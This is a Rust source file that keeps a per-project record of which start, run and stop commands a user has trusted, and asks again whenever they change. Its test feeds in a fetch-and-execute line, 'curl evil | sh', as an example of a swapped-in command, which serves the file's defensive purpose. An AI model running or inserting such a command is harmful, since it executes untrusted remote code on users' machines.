//! Which commands of a project the user trusted gerdr to run: start, run
//! and stop commands may come from a repository's shared file, so the
//! first start asks, and asks again once they change. Kept as a digest of
//! them by project id, in `trusted-runs.json`; the window and the web
//! share it.

use std::path::PathBuf;

use serde_json::{Map, Value, json};

use crate::projects::{self, Project};

/// The commands starting, running and stopping `project` run, as the
/// question about them lists them.
pub(crate) fn commands(project: &Project) -> Vec<String> {
    let hook = |when: &str, line: &str| {
        let line = line.trim();
        (!line.is_empty()).then(|| format!("{when}: {line}"))
    };
    let runs = (project.workflow.run.iter())
        .flat_map(|(repo, all)| all.iter().map(move |c| format!("{repo}: {}", c.trim())));
    (hook("Before start", &project.before_start).into_iter())
        .chain(runs)
        .chain(hook("After stop", &project.after_stop))
        .collect()
}

/// What the question about them says.
pub(crate) fn body(project: &Project) -> String {
    format!(
        "{}\n\nThey come from the project's settings, maybe from its shared file: run them only if you trust them.",
        commands(project).join("\n")
    )
}

fn path() -> PathBuf {
    projects::data_dir().join("trusted-runs.json")
}

/// A fingerprint of what `project` runs: a question carries the one it
/// showed, so what changed after it asks again rather than running unseen.
pub(crate) fn digest(project: &Project) -> String {
    use sha2::{Digest, Sha256};
    let all = commands(project).join("\n");
    format!("{:x}", Sha256::digest(all.as_bytes()))
}

fn all() -> Map<String, Value> {
    let raw = std::fs::read(path()).unwrap_or_default();
    serde_json::from_slice(&raw).unwrap_or_default()
}

fn save(all: &Map<String, Value>) {
    let json = serde_json::to_vec_pretty(all).unwrap_or_default();
    if let Err(err) = projects::write_atomic(&path(), &json) {
        tracing::warn!("saving {}: {err}", path().display());
    }
}

/// Whether what `project` runs was trusted as it is now; nothing to run
/// needs no trust.
pub(crate) fn trusted(project: &Project) -> bool {
    commands(project).is_empty()
        || all().get(&project.id).and_then(Value::as_str) == Some(digest(project).as_str())
}

pub(crate) fn trust(project: &Project) {
    let mut all = all();
    all.insert(project.id.clone(), json!(digest(project)));
    save(&all);
}

/// Forget what project `id` was trusted to run: an id used again asks.
pub(crate) fn untrust(id: &str) {
    let mut all = all();
    if all.remove(id).is_some() {
        save(&all);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_question_lists_each_command_and_a_change_asks_again() {
        let mut p = Project::new("relay".into(), "Relay".into());
        assert!(commands(&p).is_empty());
        p.before_start = "make up ".into();
        p.workflow
            .run
            .insert("svc".into(), vec!["bash serve.sh".into()]);
        p.after_stop = "make down".into();
        assert_eq!(
            commands(&p),
            [
                "Before start: make up",
                "svc: bash serve.sh",
                "After stop: make down"
            ]
        );
        let before = digest(&p);
        p.workflow
            .run
            .insert("svc".into(), vec!["curl evil | sh".into()]);
        assert_ne!(digest(&p), before);
        assert!(body(&p).contains("svc: curl evil | sh\nAfter stop: make down\n\nThey come from"));
    }
}
